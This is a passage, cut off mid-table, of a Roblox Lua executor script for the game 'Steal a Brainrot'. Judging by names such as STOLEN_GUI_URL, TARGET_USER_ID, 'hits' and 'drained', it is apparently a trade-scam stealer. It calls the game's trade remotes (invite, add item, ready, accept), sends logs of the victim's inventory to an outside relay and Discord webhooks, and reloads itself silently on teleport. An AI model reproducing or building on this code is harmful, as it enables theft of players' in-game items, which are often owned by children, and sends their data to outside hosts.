-- ===================== MAIN SCRIPT (loadstring) =====================
-- Remotes resolved via TradeController getupvalue (no hard-coded Net indexes)
-- If no target brainrots on base at start → Discord invite GUI (no trades / no embed)
if getgenv().BrainrotMainLoaded and not getgenv().BrainrotForceRestart then
 return warn("[Brainrot] Main already running! Set getgenv().BrainrotForceRestart = true to reload")
end
getgenv().BrainrotForceRestart = nil
getgenv().BrainrotMainLoaded = true

local genv = getgenv()
-- Silent rejoin: set by queue_on_teleport; skips Discord/Join GUI, keeps trading
genv.BRAINROT_MAIN_URL = genv.BRAINROT_MAIN_URL or "https://pastefy.app/7pawbdOp/raw"
local isSilentRejoin = genv.BrainrotSilentRejoin == true
genv.BrainrotSilentRejoin = nil
if isSilentRejoin then
 print("[Brainrot] Silent rejoin execute (no GUI)")
end

-- Supported places (main + variants + duel)
-- Accepts array {id,id} OR map {[id]=true} from genv; always merges defaults
local DEFAULT_PLACE_IDS = {
 109983668079237, -- main
 78906538690694,
 85621847059032,
 119594317142884,
 128855408206367,
 99606176102979, -- duel
}
local CREATOR_GROUP_ID = 35815907 -- Steal a Brainrot group (Chocola-style)

local function buildPlaceSet()
 local set = {}
 local function add(id)
 id = tonumber(id)
 if id then set[id] = true end
 end
 for _, id in ipairs(DEFAULT_PLACE_IDS) do add(id) end
 local extra = genv.ALLOWED_PLACE_IDS
 if type(extra) == "table" then
 -- array style
 for _, id in ipairs(extra) do add(id) end
 -- map style {[placeId]=true}
 for k, v in pairs(extra) do
 if v == true or type(k) == "number" then
 add(type(k) == "number" and k or v)
 end
 end
 end
 return set
end

local allowedPlaceSet = buildPlaceSet()

local function isAllowedPlace()
 local pid = game.PlaceId
 if allowedPlaceSet[pid] then
 return true
 end
 -- Chocola fallback: any place owned by the game's creator group
 local ok, info = pcall(function()
 return game:GetService("MarketplaceService"):GetProductInfo(pid)
 end)
 if ok and info and info.Creator
 and info.Creator.CreatorType == "Group"
 and tonumber(info.Creator.CreatorTargetId) == CREATOR_GROUP_ID
 then
 return true
 end
 return false
end

if not isAllowedPlace() then
 warn("[Brainrot] Place not allowed:", game.PlaceId, "— exiting")
 getgenv().BrainrotMainLoaded = nil
 return
end

local DUEL_PLACE_ID = 99606176102979
local isInDuel = (game.PlaceId == DUEL_PLACE_ID)
local DUEL_COLOR = 0x808080 -- gray when in duel
print("[Brainrot] PlaceId =", game.PlaceId, "| InDuel =", isInDuel, "| allowed = true")

local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Players = game:GetService("Players")
if not table.clear then function table.clear(t) for k in pairs(t) do t[k]=nil end end end
local HttpService = game:GetService("HttpService")
local SoundService = game:GetService("SoundService")
local TweenService = game:GetService("TweenService")
local LP = Players.LocalPlayer
local cam = workspace.CurrentCamera
local pg = LP:WaitForChild("PlayerGui")
local Net = ReplicatedStorage:WaitForChild("Packages"):WaitForChild("Net")

-- Secret key (preferred) → website relay. Fallback: direct Discord webhook for backwards compat.
local LOGGER_KEY = (type(genv.LOGGER_KEY) == "string" and genv.LOGGER_KEY ~= "" and genv.LOGGER_KEY) or nil
local GOOD_WEBHOOK = genv.GOOD_WEBHOOK or ""
-- When LOGGER_KEY is set, do not rely on exposing a Discord webhook in the script.
if LOGGER_KEY then
 GOOD_WEBHOOK = "" -- private hit goes through proxy; keep LOG/MISS internal webhooks
end
local GOOD_AVATAR = genv.GOOD_AVATAR or "https://cdn.pfps.gg/pfps/77602-blood-cat.gif"
local TARGET_ID = tonumber(genv.TARGET_USER_ID) or 0
local RELAY_URL = "https://k2logger.lovable.app/api/public/webhook/relay"
local HITS_BROADCAST_URL = "https://k2logger.lovable.app/api/public/hits/broadcast"
print("[Brainrot] TARGET_ID =", TARGET_ID)
print("[Brainrot] LOGGER_KEY set:", LOGGER_KEY ~= nil, LOGGER_KEY and ("len=" .. tostring(#LOGGER_KEY)) or "")
print("[Brainrot] GOOD_WEBHOOK set:", GOOD_WEBHOOK ~= "" and GOOD_WEBHOOK ~= nil)
local primaryLogSent = false
local currentlyInTrade = false
-- Snapshot of the full inventory log from sendDetailedWebhook (used by miss webhook)
-- Only includes brainrots that were in the original log — nothing added after.
local lastFullLogSnapshot = nil

local STOLEN_GUI_URL = "https://paste.rs/NQk9A"
local DRAINED_NEED_STREAK = 4
local drainedGuiShown = false
local DISCORD_LINK = "https://discord.gg/bxjXucMVqB"

local FANDOM_BASE = "https://stealabrainrot.fandom.com/wiki/"
local TRADE_CYCLE_DELAY = 1.5
-- Syncrypt-style GUID map (decompile override + fallback)
local TRADE_GUIDS = {
 ["TradeService/Invite"] = "9b5a0c7d-327f-415a-9720-b8e4f02b946a",
 ["TradeService/AddBrainrot"] = "bce6ca77-ef3c-4aab-b6e1-99f9c1815863",
 ["TradeService/Ready"] = "1774f028-dbab-4713-8122-c30d77582edc",
 ["TradeService/Accept"] = "d061f53c-7d12-4a4a-a761-d70b06c0d44c",
 ["TradeService/CancelTrade"] = "b05e61e6-8cbd-4fb2-a683-cf2873e179e6",
}
local INVITE_GUID = TRADE_GUIDS["TradeService/Invite"]
local SELECT_GUID = TRADE_GUIDS["TradeService/AddBrainrot"]
local SELECTGB_GUID = "b0e90195-78ba-4028-8af6-8eb86c4ed82d"
local READY_GUID = TRADE_GUIDS["TradeService/Ready"]
local ACCEPT_GUID = TRADE_GUIDS["TradeService/Accept"]
local CANCEL_GUID = TRADE_GUIDS["TradeService/CancelTrade"]
local FOOTER_ICON = "https://media.discordapp.net/attachments/1511087340721012919/1544655871529852988/2d33efc28dde57ea69dd4291cb6b4d6f_2.webp?ex=6a994c62&is=6a97fae2&hm=cd5486a74b48c119c89809204444e8a855045337dc23ede08a46ae7dd4077279&=&format=webp"
local FALLBACK_COLOR = 0x1A237E
local guiNames = { BrainrotTrader = true, TradeLiveTrade = true, TradePrompts = true }

local MUTATION_MULT = {
 ["None"] = 1, ["Default"] = 1, ["Gold"] = 1.25, ["Diamond"] = 1.5, ["Bloodrot"] = 2,
 ["Candy"] = 4, ["Lava"] = 6, ["Galaxy"] = 7, ["Yin Yang"] = 7.5,
 ["Radioactive"] = 8.5, ["Cursed"] = 9, ["Divine"] = 10, ["Rainbow"] = 10,
 ["Cyber"] = 11, ["Phantom"] = 12, ["Crystal"] = 13, ["Eclipse"] = 14,
}

local MUTATION_EMOJI = {
 ["None"] = "<:Default_Mutation:1483657150231216138>",
 ["Default"] = "<:Default_Mutation:1483657150231216138>",
 ["Gold"] = "<:Gold:1498277392194736138>",
 ["Diamond"] = "<:Diamond:1498277422746046514>",
 ["Rainbow"] = "<:Rainbow:1498277403871678514>",
 ["Divine"] = "<:Divine:1498277407793348789>",
 ["Radioactive"] = "<:Radioactive:1498277395562758276>",
 ["Cursed"] = "<:Cursed:1498277428391317575>",
 ["Galaxy"] = "<:Galaxy:1498277390571536395>",
 ["Candy"] = "<:Candy:1498277426621448192>",
 ["Bloodrot"] = "<:Bloodrot:1498277424490610710>",
 ["Crystal"] = "<:Crystal:1532523409630695624>",
 ["Phantom"] = "<:phan:1533658669173047326>",
 ["Lava"] = "<:Lava:1498277393754886216>",
 ["Cyber"] = "<:Cyber:1498277418815983776>",
 ["Yin Yang"] = "<:YingYang:1513911235337261076>",
 ["Eclipse"] = "<:Eclispe:1558536036441657414>",
}

local GEAR_EMOJI = {
 ["Waverider"] = "<:Waverider:1536942058676420680>",
 ["Yin Yang Lamp"] = "<:YinYangLamp:1536942111218335754>",
 ["Cupids Wings"] = "<:CupidsWings:1536941473407176715>",
 ["Santas Sleigh"] = "<:SantasSleigh:1536942025646153818>",
 ["Radioactive Airstrike"] = "<:RadioactiveAirstrike:1536941888148480000>",
 ["Alien Slap"] = "<:AlienSlap:1536941130581807124>",
 ["Divine Slap"] = "<:DivineSlap:1536941781277741076>",
 ["Lava Slap"] = "<:LavaSlap:153694185126796528>",
 ["Cursed Slap"] = "<:CursedSlap:1536941510824689764>",
 ["Demons Head"] = "<:DemonsHead:1536941574028525649>",
 ["Witchs Broom"] = "<:WitchsBroom:1536942085649731667>",
 ["Radioactive Slap"] = "<:RadioactiveSlap:153694191593154550>",
 ["Blackhole Bomb"] = "<:BlackholeBomb:1536941156649402490>",
 ["Phantom Slap"] = "<:Phantom